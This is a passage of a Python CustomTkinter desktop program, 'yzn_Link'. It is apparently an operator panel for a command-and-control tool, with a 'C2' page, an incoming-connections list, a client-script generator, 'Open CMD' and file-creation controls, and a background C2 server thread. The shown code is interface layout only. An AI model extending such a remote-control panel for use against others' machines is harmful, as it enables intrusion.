                ent_path.insert(0, folder)
                sync()

        def remove():
            frame.destroy()
            for item in all_frames:
                if item["frame"] == frame:
                    all_frames.remove(item)
                    break
            update_frame_numbers()

        sw_name = y.CTkSwitch(frame, text="Name File", variable=var_name, onvalue=1, offvalue=0, progress_color=app_theme["accent"], font=("Arial", 10), command=sync)
        sw_name.place(x=15, y=15)
        ent_name = CTkEntry(frame, width=330, height=26)
        ent_name.place(x=115, y=15)
        frame_data["ent_name"] = ent_name
        if saved_data and saved_data["file_name"]:
            ent_name.insert(0, saved_data["file_name"])

        sw_path = y.CTkSwitch(frame, text="Folder Path", variable=var_path, onvalue=1, offvalue=0, progress_color=app_theme["accent"], font=("Arial", 10), command=sync)
        sw_path.place(x=15, y=55)
        ent_path = CTkEntry(frame, width=270, height=26)
        ent_path.place(x=120, y=53)
        frame_data["ent_path"] = ent_path
        if saved_data and saved_data["dir_path"]:
            ent_path.insert(0, saved_data["dir_path"])

        btn_dir = y.CTkButton(frame, text="📁", width=40, height=36, fg_color="#141416", hover_color="#222226", text_color=app_theme["accent"], font=("Arial", 14), command=browse)
        btn_dir.place(x=400, y=50)

        sw_note = y.CTkSwitch(frame, text="Enable Notepad", variable=var_note, onvalue=1, offvalue=0, progress_color=app_theme["accent"], font=("Arial", 10), command=sync)
        sw_note.place(x=15, y=95)

        btn_note = y.CTkButton(
            frame,
            text="📝 Open Notepad",
            width=300,
            height=26,
            fg_color="#141416",
            hover_color="#222226",
            text_color=app_theme["accent"],
            font=("Arial", 11, "bold"),
            command=lambda: open_notepad_window(frame_data),
        )
        btn_note.place(x=140, y=95)
        FIXED_BUTTONS.append(btn_note)

        btn_del = y.CTkButton(frame, text="حذف", width=100, height=26, fg_color="#FF4D4D", hover_color="#cc0000", text_color="#FFFFFF", font=("Arial", 11, "bold"), command=remove)
        btn_del.place(x=15, y=135)

        num_lbl = y.CTkLabel(frame, text="", text_color="grey", font=("Arial", 14, "bold"))
        num_lbl.place(x=420, y=138)
        frame_data["num_lbl"] = num_lbl

        all_frames.append(frame_data)
        sync()
        apply_btn_color_to(frame)
        update_frame_numbers()

    bt_close_sal2 = y.CTkButton(fr1, text="Back and Save", width=100, height=30, fg_color=app_theme["accent"], text_color="#000000", command=save_and_close2)
    bt_close_sal2.place(x=10, y=10)

    btn_folder2 = y.CTkButton(
        fr1,
        text="📁",
        width=40,
        height=30,
        fg_color="#141416",
        hover_color="#222226",
        text_color=app_theme["accent"],
        font=("Arial", 16),
        command=export_file_config_script,
    )
    btn_folder2.place(x=120, y=10)

    label_title2 = y.CTkLabel(fr1, text="إعدادات ثانية : Settings 2", text_color="grey", font=("Arial", 13, "bold"))
    label_title2.place(x=170, y=12)

    status_lbl2 = y.CTkLabel(yznp6, text="", text_color="grey", font=("Arial", 10), anchor="w", width=450)
    status_lbl2.place(x=15, y=430)

    switch_var_delay = y.IntVar(value=1 if file_delay_enabled else 0)
    soww_file_delay = y.CTkSwitch(yznp6, text="File Delay", variable=switch_var_delay, onvalue=1, offvalue=0, progress_color=app_theme["accent"], font=("Arial", 10), command=toggle_delay_state)
    soww_file_delay.place(x=25, y=60)

    evll_file_delay = CTkEntry(yznp6, width=350, height=28)
    evll_file_delay.place(x=125, y=58)
    evll_file_delay.insert(0, str(file_delay_value))

    def browse_global_dir():
        folder = fd.askdirectory(parent=yznp6, title="Select Default Directory")
        if folder:
            evll_global_path.delete(0, "end")
            evll_global_path.insert(0, folder)

    lbl_global_path = y.CTkLabel(yznp6, text="Default Path", text_color="#CCCCCC", font=("Arial", 10, "bold"))
    lbl_global_path.place(x=25, y=98)

    evll_global_path = CTkEntry(yznp6, width=305, height=28)
    evll_global_path.place(x=125, y=96)
    if global_default_path:
        evll_global_path.insert(0, global_default_path)

    btn_global_dir = y.CTkButton(
        yznp6,
        text="📁",
        width=40,
        height=28,
        fg_color="#141416",
        hover_color="#222226",
        text_color=app_theme["accent"],
        font=("Arial", 14),
        command=browse_global_dir,
    )
    btn_global_dir.place(x=435, y=96)

    label_title3 = y.CTkLabel(
        yznp6,
        text="(==================================================================================)",
        text_color="grey",
        font=("Arial", 10, "bold"),
    )
    label_title3.place(x=1, y=130)

    btn_plus = y.CTkButton(
        yznp6,
        text="+",
        width=40,
        height=30,
        fg_color=app_theme["accent"],
        text_color="#000000",
        font=("Arial", 16, "bold"),
        command=lambda: create_feature_frame(None),
    )
    btn_plus.place(x=25, y=165)

    def only_4_digits(new_text):
        return new_text == "" or (new_text.isascii() and new_text.isdigit() and len(new_text) <= 4)

    evll_copied_box = CTkEntry(yznp6, width=55, height=30, validate="key", validatecommand=(yznp6.register(only_4_digits), "%P"))
    evll_copied_box.place(x=75, y=165)

    last_value = {"v": ""}

    def sync_boxes(event=None):
        try:
            if not yznp6.winfo_exists():
                return
        except Exception:
            return
        try:
            box_val = evll_copied_box.get()
            main_val = evll3.get()
            if box_val != last_value["v"]:
                if main_val != box_val:
                    evll3.delete(0, "end")
                    evll3.insert(0, box_val)
                main_val = evll3.get()
                if evll_copied_box.get() != main_val:
                    evll_copied_box.delete(0, "end")
                    evll_copied_box.insert(0, main_val)
                last_value["v"] = main_val
            elif main_val != last_value["v"]:
                evll_copied_box.delete(0, "end")
                evll_copied_box.insert(0, main_val)
                last_value["v"] = main_val
        except Exception:
            pass

    def sync_loop():
        sync_boxes()
        try:
            if yznp6.winfo_exists():
                yznp6.after(200, sync_loop)
        except Exception:
            pass

    frames_area = y.CTkScrollableFrame(yznp6, width=455, height=200, fg_color="#232526")
    frames_area.place(x=10, y=205)

    if "saved_frames_data" in globals() and saved_frames_data:
        for f_data in saved_frames_data:
            create_feature_frame(saved_data=f_data)

    try:
        last_value["v"] = evll3.get()
        evll_copied_box.delete(0, "end")
        evll_copied_box.insert(0, last_value["v"])
        evll3.bind("<KeyRelease>", sync_boxes, add="+")
    except Exception:
        pass

    evll_copied_box.bind("<KeyRelease>", sync_boxes, add="+")
    sync_loop()
    toggle_delay_state()
    apply_btn_color_to(yznp6, frames_area)


def show_page_settings():
    global set_yzn, frame1, frame_yzn, network_textbox
    if frame_yzn:
        frame_yzn.place_forget()
    if set_yzn:
        set_yzn.place_forget()
    if frame1:
        frame1.place(x=151, y=60)
        if network_textbox:
            network_textbox.configure(state="normal")
            network_textbox.delete("0.0", "end")
            network_textbox.insert("0.0", get_all_network_interfaces())
            network_textbox.configure(state="disabled")


def set_password():
    global yznp4, set_yzn, frame1, frame_yzn, frame3, wifi_status_label, ethernet_status_label, path_label_1, path_label_2, network_textbox, evll2, evll3, saved_cmd_count_val, saved_file_count_val, yzn_main_box
    yznp4 = y.CTkToplevel(yzn)
    yznp4.geometry("1000x500")
    yznp4.configure(fg_color=app_theme["bg"])
    yznp4.overrideredirect(True)
    yznp4.resizable(False, False)
    round_corners(yznp4, 15)
    center(yznp4, 1000, 500)
    yznp4.grab_set()
    yznp4.focus_force()

    def create_digit_var_3():
        var = y.StringVar(value=saved_cmd_count_val if saved_cmd_count_val else "")
        var.trace_add("write", lambda *args, v=var: v.set("".join(filter(str.isdigit, v.get()))[:3]))
        return var

    def create_digit_var_4():
        var = y.StringVar(value=saved_file_count_val if saved_file_count_val else "")
        var.trace_add("write", lambda *args, v=var: v.set("".join(filter(str.isdigit, v.get()))[:4]))
        return var

    def create_digit_var_general():
        var = y.StringVar()
        var.trace_add("write", lambda *args, v=var: v.set("".join(filter(str.isdigit, v.get()))[:4]))
        return var

    var2 = create_digit_var_3()
    var3 = create_digit_var_4()
    var4 = create_digit_var_general()
    var5 = create_digit_var_general()
    var6 = create_digit_var_general()
    var7 = create_digit_var_general()
    var8 = create_digit_var_general()
    var9 = create_digit_var_general()

    set_yzn = y.CTkScrollableFrame(yznp4, height=429, width=827, corner_radius=5, fg_color=app_theme["bg"])
    set_yzn.place(x=151, y=60)

    frame1 = y.CTkFrame(yznp4, height=439, width=848, corner_radius=5, fg_color=app_theme["frame_bg"])
    frame_yzn = y.CTkFrame(yznp4, height=439, width=848, corner_radius=5, fg_color=app_theme["frame_bg"])

    yzn_top_frame = y.CTkFrame(frame_yzn, height=55, width=840, corner_radius=5, fg_color="#1A1A1A")
    yzn_top_frame.place(x=5, y=2)

    mid_label = y.CTkLabel(yzn_top_frame, text="📞 الوارده الاتصلات ", text_color="#00FF0D", font=("Arial", 15, "bold"))
    mid_label.place(x=745, y=1)

    yzn_main_box = y.CTkScrollableFrame(frame_yzn, height=320, width=840, corner_radius=5, fg_color="#1A1A1A")
    yzn_main_box.place(x=5, y=59)

    yzn_bottom_frame = y.CTkFrame(frame_yzn, height=55, width=840, corner_radius=8, fg_color="#1A1A1A")
    yzn_bottom_frame.place(x=5, y=381)

    btn_clear_all = y.CTkButton(
        yzn_bottom_frame,
        text="مسح كل الرسائل",
        width=135,
        height=37,
        fg_color="#dc2626",
        text_color="#ffffff",
        hover_color="#b91c1c",
        font=("Arial", 11, "bold"),
        command=clear_all_client_messages,
    )
    btn_clear_all.place(x=425, y=9)
    FIXED_BUTTONS.append(btn_clear_all)

    btn_client = y.CTkButton(
        yzn_bottom_frame,
        text="Creating the client",
        width=120,
        height=37,
        fg_color=app_theme["accent"],
        text_color="#000000",
        hover_color="#98e628",
        font=("Arial", 11, "bold"),
        command=create_client_script_file,
    )
    btn_client.place(x=570, y=9)
    FIXED_BUTTONS.append(btn_client)

    btn_test_notif = y.CTkButton(
        yzn_bottom_frame,
        text="Test Notification",
        width=125,
        height=37,
        fg_color="#6366f1",
        text_color="#FFFFFF",
        hover_color="#4f46e5",
        font=("Arial", 11, "bold"),
        command=trigger_fake_notification,
    )
    btn_test_notif.place(x=705, y=9)
    FIXED_BUTTONS.append(btn_test_notif)

    frame2 = y.CTkFrame(yznp4, height=439, width=151, corner_radius=5, fg_color=app_theme["bg"])
    frame2.place(x=1, y=60)

    frame3 = y.CTkFrame(yznp4, height=59, width=847, corner_radius=5, fg_color=app_theme["bg"])
    frame3.place(x=152, y=1)

    frame4 = y.CTkFrame(yznp4, height=59, width=150, corner_radius=5, fg_color=app_theme["bg"])
    frame4.place(x=1, y=1)

    set_frame_1 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_1.grid(row=0, column=0, padx=5, pady=5, sticky="ew")

    set_frame_2 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_2.grid(row=1, column=0, padx=5, pady=5, sticky="ew")

    set_frame_3 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_3.grid(row=2, column=0, padx=5, pady=5, sticky="ew")

    set_frame_4 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_4.grid(row=3, column=0, padx=5, pady=5, sticky="ew")

    set_frame_5 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_5.grid(row=4, column=0, padx=5, pady=5, sticky="ew")

    set_frame_6 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_6.grid(row=5, column=0, padx=5, pady=5, sticky="ew")

    set_frame_7 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_7.grid(row=6, column=0, padx=5, pady=5, sticky="ew")

    set_frame_8 = y.CTkFrame(set_yzn, height=50, width=815, corner_radius=15, fg_color=app_theme["frame_bg"])
    set_frame_8.grid(row=7, column=0, padx=5, pady=5, sticky="ew")

    y.CTkLabel(set_frame_1, text="Open CMD", text_color=app_theme["accent"], font=("Arial", 15, "italic")).place(x=10, y=8)
    y.CTkLabel(set_frame_2, text="Creating files", text_color=app_theme["accent"], font=("Arial", 15, "italic")).place(x=10, y=8)

    evll2 = CTkEntry(set_frame_1, width=45, height=30, textvariable=var2)
    evll2.place(x=695, y=10)

    y.CTkButton(set_frame_1, text="⚙️", width=8, height=10, corner_radius=5, fg_color="transparent", hover_color="#222222", command=sal, font=("Arial", 14, "bold")).place(x=655, y=14)

    evll3 = CTkEntry(set_frame_2, width=55, height=30, textvariable=var3)
    evll3.place(x=690, y=10)

    y.CTkButton(set_frame_2, text="⚙️", width=8, height=10, corner_radius=5, fg_color="transparent", hover_color="#222222", command=sal_2, font=("Arial", 14, "bold")).place(x=655, y=14)

    evll4 = CTkEntry(set_frame_3, width=55, height=30, textvariable=var4)
    evll4.place(x=690, y=10)
    evll5 = CTkEntry(set_frame_4, width=55, height=30, textvariable=var5)
    evll5.place(x=690, y=10)
    evll6 = CTkEntry(set_frame_5, width=55, height=30, textvariable=var6)
    evll6.place(x=690, y=10)
    evll7 = CTkEntry(set_frame_6, width=55, height=30, textvariable=var7)
    evll7.place(x=690, y=10)
    evll8 = CTkEntry(set_frame_7, width=55, height=30, textvariable=var8)
    evll8.place(x=690, y=10)
    evll9 = CTkEntry(set_frame_8, width=55, height=30, textvariable=var9)
    evll9.place(x=690, y=10)

    y.CTkButton(set_frame_1, text="now", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=open_cmd, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_2, text="now 2", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=create_files, font=("Arial", 13, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_3, text="3", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_4, text="4", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_5, text="5", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_6, text="6", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_7, text="7", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)
    y.CTkButton(set_frame_8, text="8", height=30, width=50, corner_radius=10, fg_color=app_theme["accent"], text_color="#000000", command=yzn0, font=("Arial", 15, "italic")).place(x=755, y=8)

    y.CTkButton(frame4, text="⚙️", width=61, height=20, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=show_page_settings, font=("Arial", 11, "bold")).place(x=1, y=25)

    bt8 = y.CTkButton(frame4, text="Exit", width=60, height=20, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=yzn0, font=("Arial", 11, "bold"))
    bt8.place(x=1, y=2)
    FIXED_BUTTONS.append(bt8)

    bt20 = y.CTkButton(frame4, text="Back", width=60, height=20, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=back_to_main, font=("Arial", 11, "bold"))
    bt20.place(x=70, y=2)
    FIXED_BUTTONS.append(bt20)

    y.CTkButton(frame2, text="(1)N7andorgood", width=70, height=25, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=show_page_main).place(x=20, y=40)
    y.CTkButton(frame2, text="C2", width=70, height=25, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=show_page_yzn).place(x=40, y=80)

    y.CTkLabel(frame1, text="All Network Interfaces Status", text_color="#00FF7F", font=("Arial", 16, "bold")).place(x=300, y=10)
    y.CTkLabel(frame2, text=f"Welcome {current_user}", text_color="red", font=("Arial", 16)).place(x=15, y=5)

    network_textbox = y.CTkTextbox(frame1, width=815, height=375, fg_color="#1A1A1A", text_color="#00FF7F", font=("Consolas", 12))
    network_textbox.place(x=15, y=45)
    network_textbox.insert("0.0", get_all_network_interfaces())
    network_textbox.configure(state="disabled")

    wifi_status_label = y.CTkLabel(frame3, text="Loading Wi-Fi...", text_color="#00FF7F", font=("Arial", 10, "bold"))
    wifi_status_label.place(x=3, y=5)

    ethernet_status_label = y.CTkLabel(frame3, text="Loading Ethernet...", text_color="#00FF7F", font=("Arial", 10, "bold"))
    ethernet_status_label.place(x=3, y=25)

    path_label_1 = y.CTkLabel(frame3, text="Loading File Path...", text_color="#38bdf8", font=("Arial", 10, "bold"))
    path_label_1.place(x=150, y=5)

    path_label_2 = y.CTkLabel(frame3, text="Loading Desktop Path...", text_color="#38bdf8", font=("Arial", 10, "bold"))
    path_label_2.place(x=150, y=25)

    update_network_display()
    apply_btn_color_to(yznp4, set_yzn)


def set_text():
    global label, label1, label2, lavel3
    label = y.CTkLabel(yzn, text="Hello, Im Yazan, and this is my project yzn_Link", text_color="#CCCCCC", font=("Arial", 30, "italic"))
    label.place(x=200, y=100)
    label1 = y.CTkLabel(yzn, text="yazan", text_color="#CCCCCC", font=("Arial", 30, "italic"))
    label1.place(x=450, y=20)
    label2 = y.CTkLabel(yzn, text="Choose lava", text_color="#CCCCCC", font=("Arial", 30, "italic"))
    label2.place(x=410, y=150)
    lavel3 = y.CTkLabel(yzn, text="( Write password )", text_color="#00FF00", font=("Arial", 20, "italic"))
    lavel3.place(x=420, y=250)


def set_restart():
    btl = y.CTkButton(yzn, text="colors", width=90, height=30, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=yzn2, font=("Arial", 20, "italic"))
    btl.place(x=10, y=45)
    FIXED_BUTTONS.append(btl)

    bt1 = y.CTkButton(yzn, text="info", width=90, height=30, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=set_info, font=("Arial", 20, "bold"))
    bt1.place(x=10, y=80)
    FIXED_BUTTONS.append(bt1)

    bt2 = y.CTkButton(yzn, text="Exit", width=90, height=30, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", command=yzn0, font=("Arial", 20, "bold"))
    bt2.place(x=10, y=10)
    FIXED_BUTTONS.append(bt2)


def set_swact():
    global evll0, switch_eye
    bt3 = y.CTkButton(yzn, text="lava1", fg_color=app_theme["accent"], width=150, height=40, text_color="#000000", command=yzn1, hover_color="#FF4D4D", font=("Arial", 20, "bold"))
    bt3.place(x=425, y=310)
    FIXED_BUTTONS.append(bt3)

    bt4 = y.CTkButton(yzn, text="lava2 has a Password ", width=125, height=50, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", command=yzn3, hover_color="#FF4D4D", font=("Arial", 20, "bold"))
    bt4.place(x=390, y=370)
    FIXED_BUTTONS.append(bt4)

    bt5 = y.CTkButton(yzn, text="next", width=90, height=35, corner_radius=5, fg_color=app_theme["accent"], text_color="#000000", hover_color="#FF4D4D", font=("Arial", 20, "bold"), command=set_w)
    bt5.path = None
    bt5.place(x=650, y=200)
    FIXED_BUTTONS.append(bt5)

    evll0 = CTkEntry(yzn, width=300, height=35, text_color="#2ecc71", placeholder_text="lava1 and lava2 has a Password", show="*")
    evll0.place(x=345, y=200)

    switch_eye = CTkSwitch(yzn, text="", width=45, height=25, progress_color=app_theme["accent"], command=toggle_show, font=("Arial", 14))
    switch_eye.place(x=300, y=205)


if __name__ == "__main__":
    yzn = y.CTk()
    yzn.geometry("1000x500")
    yzn.configure(fg_color="#000000")
    yzn.eval("tk::PlaceWindow . center")
    yzn.overrideredirect(True)
    yzn.resizable(False, False)
    round_corners(yzn, 15)
    center(yzn, 1000, 500)
    y.set_default_color_theme("green")

    set_restart()
    set_text()
    set_swact()

    yzn.attributes("-alpha", app_theme["opacity"])

    threading.Thread(target=configure_yggdrasil_background, daemon=True).start()
    start_c2_server_thread()

    yzn.mainloop()